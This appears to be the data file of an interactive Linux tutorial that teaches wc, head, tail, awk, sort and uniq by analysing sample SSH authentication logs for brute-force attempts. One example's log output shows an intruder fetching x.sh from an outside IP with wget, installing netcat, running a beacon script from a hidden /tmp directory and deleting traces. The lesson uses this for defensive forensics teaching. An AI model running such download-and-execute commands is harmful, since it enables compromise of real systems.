    label: 'Counting with wc',
    group: 'text',
    icon: 'M5 9h14M5 15h14M10 3 8 21M16 3l-2 18',
    title: 'Counting with wc',
    lead: '`wc -l` counts lines. In a log, lines are events, so filter with grep first and count what is left.',
    ref: [
      ['wc file', 'Lines, words, bytes, name'],
      ['wc -l file', 'Lines only'],
      ['wc -l a b', 'Each file plus a total'],
      ["grep 'x' file | wc -l", 'Filter, then count'],
      ["grep -c 'x' file", 'The same count in one command'],
    ],
    examples: [
      {
        title: 'Lines, words, bytes',
        code: `wc auth.log
wc -l auth.log auth2.log`,
        cwd: '~/logs',
        out: `  5415  75913 549080 auth.log
  5415 auth.log
  1063 auth2.log
  6478 total`,
      },
      {
        title: 'Filter, then count',
        code: `grep 'Invalid user' auth.log | wc -l
grep -c 'Invalid user' auth.log`,
        cwd: '~/logs',
        out: `859
859`,
        note: 'Same number two ways.',
      },
      {
        title: 'Count the right thing',
        code: `grep 'Failed password' auth.log | grep 'profile1' | wc -l
grep 'Accepted password' auth.log | grep 'profile1' | wc -l`,
        cwd: '~/logs',
        out: `293
8`,
      },
      {
        title: 'Counting first gives nothing to filter',
        code: `wc -l auth.log | grep -c 'Failed'`,
        cwd: '~/logs',
        out: `0`,
        note: 'Zero: wc’s only output is “5415 auth.log”, which doesn’t contain Failed. Always grep first.',
      },
    ],
    traps: [
      'Order matters: `grep … | wc -l`, never `wc -l … | grep`.',
      'A line count is events, not users or IPs. For “how many different…” see sort and uniq.',
      'A live log keeps growing: count it twice and you may get two numbers.',
    ],
  },

  // ---------------------------------------------------------------- 19
  {
    id: 'headtail',
    num: '19',
    label: 'head and tail',
    group: 'text',
    icon: 'M12 3v18M7 8l5-5 5 5M7 16l5 5 5-5',
    title: 'Viewing lines with head and tail',
    lead: '`head` shows the start of a file, `tail` the end. Together they cut out any single line.',
    ref: [
      ['head file', 'First 10 lines'],
      ['head -n 20 file', 'First 20'],
      ['tail file', 'Last 10 lines'],
      ['tail -n 20 file', 'Last 20'],
      ['head -n 99 file | tail -n 1', 'Exactly line 99'],
      ['tail -n 44 file | head -n 1', 'The 44th line from the end'],
      ['cat -n file | head -n 99 | tail -n 1', 'Line 99 with its number, to double-check'],
    ],
    examples: [
      {
        title: 'Where the log starts and ends',
        code: `head -n 3 auth.log
tail -n 2 auth.log`,
        cwd: '~/logs',
        out: `Mar 15 00:17:01 server01 CRON[18732]: pam_unix(cron:session): session opened for user root(uid=0) by (uid=0)
Mar 15 00:17:02 server01 CRON[18732]: pam_unix(cron:session): session closed for user root
Mar 15 01:17:01 server01 CRON[18740]: pam_unix(cron:session): session opened for user root(uid=0) by (uid=0)
Mar 21 23:17:01 server01 CRON[19583]: pam_unix(cron:session): session opened for user root(uid=0) by (uid=0)
Mar 21 23:17:02 server01 CRON[19583]: pam_unix(cron:session): session closed for user root`,
      },
      {
        title: 'Exactly line 99',
        code: `head -n 99 auth.log | tail -n 1
cat -n auth.log | head -n 99 | tail -n 1`,
        cwd: '~/logs',
        out: `Mar 16 02:36:02 server01 sshd[2298]: Connection closed by invalid user oracle 175.126.176.21 port 60731 [preauth]
    99	Mar 16 02:36:02 server01 sshd[2298]: Connection closed by invalid user oracle 175.126.176.21 port 60731 [preauth]`,
        note: 'head keeps lines 1–99; tail keeps the last of those.',
      },
      {
        title: 'The 44th line from the end',
        code: `tail -n 44 auth.log | head -n 1`,
        cwd: '~/logs',
        out: `Mar 21 07:51:14 server01 sshd[18722]: Accepted password for profile1 from 192.168.86.23 port 44166 ssh2`,
      },
      {
        title: 'The default is 10',
        code: `head auth.log | wc -l`,
        cwd: '~/logs',
        out: `10`,
      },
    ],
    traps: [
      'From the top: `head` then `tail`. From the bottom: `tail` then `head`. Swapping them gives a different line.',
      'Without `-n` you get 10 lines.',
    ],
  },

  // ---------------------------------------------------------------- 20
  {
    id: 'awk',
    num: '20',
    label: 'awk, sort, uniq',
    group: 'text',
    icon: 'M4 4h4v16H4zM10 4h4v16h-4zM16 4h4v16h-4z',
    title: 'Fields with awk, counts with sort and uniq',
    lead: '`awk` splits each line on spaces into fields `$1`, `$2`… and prints the ones you name. `sort | uniq -c` turns a list into counts.',
    ref: [
      ["awk '{print $1}' file", 'First field of every line'],
      ["awk '{print $1, $2, $3}' file", 'Several fields, separated by a space'],
      ["awk '{print NF}'", 'How many fields a line has'],
      ['sort', 'Alphabetical order'],
      ['sort -n  /  sort -nr', 'Numeric order, smallest / largest first'],
      ['sort | uniq', 'Remove repeats (uniq only merges neighbours)'],
      ['sort | uniq -c', 'Count each distinct value'],
      ['… | sort | uniq | wc -l', 'How many distinct values'],
      ['… | uniq -c | sort -nr | head', 'Top values'],
    ],
    examples: [
      {
        title: 'Pick fields',
        code: `head -n 2 auth.log | awk '{print $1, $2, $3}'`,
        cwd: '~/logs',
        out: `Mar 15 00:17:01
Mar 15 00:17:02`,
      },
      {
        title: 'Count the fields first',
        code: `grep 'port 50812' auth.log
grep 'port 50812' auth.log | awk '{print NF}'
grep 'port 50812' auth.log | awk '{print $9, $11}'`,
        cwd: '~/logs',
        out: `Mar 17 09:16:26 server01 sshd[4648]: Failed password for backup from 175.126.176.21 port 50812 ssh2
Mar 19 03:22:17 server01 sshd[31337]: Accepted password for profile1 from 175.126.176.21 port 50812 ssh2
14
14
backup 175.126.176.21
profile1 175.126.176.21`,
        note: '14 fields: $9 is the user, $11 the IP.',
      },
      {
        title: 'Which usernames did attackers try?',
        code: `grep 'Invalid user' auth.log | awk '{print $8}' | sort | uniq`,
        cwd: '~/logs',
        out: `baduser
deploy
ftpuser
git
guest
mysql
oracle
pi
postgres
support
test
user`,
      },
      {
        title: 'How often was each one tried?',
        code: `grep 'Invalid user' auth.log | awk '{print $8}' | sort | uniq -c | sort -nr`,
        cwd: '~/logs',
        out: `     93 test
     85 ftpuser
     75 postgres
     75 guest
     74 baduser
     71 oracle
     69 deploy
     67 pi
     66 user
     63 mysql
     62 support
     59 git`,
      },
      {
        title: 'Top attacking IPs',
        code: `grep 'Failed password' auth.log | grep -v 'invalid user' | awk '{print $11}' | sort | uniq -c | sort -nr | head -n 5`,
        cwd: '~/logs',
        out: `    812 175.126.176.21
    604 61.177.172.13
    377 218.92.0.112
    251 45.148.10.62
    166 103.99.0.122`,
        note: 'The `grep -v` drops invalid-user lines, where $11 is a username instead of an IP.',
      },
      {
        title: 'Which IP failed exactly 49 times?',
        code: `grep 'Failed password' auth.log | grep -v 'invalid user' | awk '{print $11}' | sort | uniq -c | grep ' 49 '`,
        cwd: '~/logs',
        out: `     49 203.0.113.77`,
      },
      {
        title: 'How many different attacker IPs?',
        code: `grep 'Invalid user' auth.log | awk '{print $10}' | sort | uniq | wc -l`,
        cwd: '~/logs',
        out: `10`,
      },
      {
        title: 'Commands run from /tmp',
        code: `grep 'PWD=' auth2.log | awk '{print $10}' | grep '/tmp' | wc -l
grep 'PWD=/tmp' auth2.log | awk '{print $6, $14, $15, $16}'`,
        cwd: '~/logs',
        out: `7
www-data COMMAND=/usr/bin/wget http://45.148.10.62/x.sh 
www-data COMMAND=/usr/bin/chmod +x x.sh
www-data COMMAND=/usr/bin/mkdir /tmp/.cache2 
www-data COMMAND=/usr/bin/cp x.sh /tmp/.cache2/
www-data COMMAND=/usr/bin/dpkg -i /tmp/nc.deb
www-data COMMAND=/usr/bin/python3 /tmp/.cache2/beacon.py 
www-data COMMAND=/usr/bin/rm x.sh `,
      },
      {
        title: 'Why sort comes before uniq',
        code: `printf 'b\\na\\nb\\n' | uniq
printf 'b\\na\\nb\\n' | sort | uniq`,
        out: `b
a
b
a
b`,
        note: 'uniq only merges repeats that are next to each other.',
      },
    ],
    traps: [
      '`uniq` without `sort` first misses repeats that aren’t on neighbouring lines.',
      'Field numbers shift between line types: on “invalid user” lines the IP is `$13`, not `$11`.',
      'Plain `sort` puts 10 before 9. Sort counts with `sort -n` (or `-nr` for largest first).',
      'Total lines (`wc -l`) and distinct values (`sort | uniq | wc -l`) answer different questions.',
    ],
  },
];

export const SANDBOX = {
  id: 'sandbox',
  num: '▶',
  label: 'Sandbox',
  group: 'run',
  icon: 'M3 4h18v16H3zM7 9l3 3-3 3M12 15h5',
  title: 'Sandbox',
  lead: 'A real Alpine Linux 3.19 machine running in your browser, with the practice files and logs. Type here, or press Try it on any example.',
};
